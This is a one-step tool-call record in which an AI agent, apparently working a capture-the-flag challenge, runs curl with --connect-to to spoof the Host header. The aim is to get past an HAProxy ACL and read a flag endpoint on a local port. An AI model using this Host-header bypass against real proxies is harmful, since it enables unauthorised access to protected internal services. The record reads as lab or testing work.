# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","accepted-exit-codes":"0","directly_call_reason":"使用 --connect-to 让 Host 头不带端口，验证 haproxy ACL 匹配后是否直接返回 flag","directly_call_tool_name":"bash","directly_call_tool_params":{"command":"curl -s -i --max-time 10 --noproxy '*' --connect-to internal.router:80:127.0.0.1:32974 http://internal.router/devices/flag/status | head -40","timeout":30},"identifier":"curl_connect_to_internal"}
```

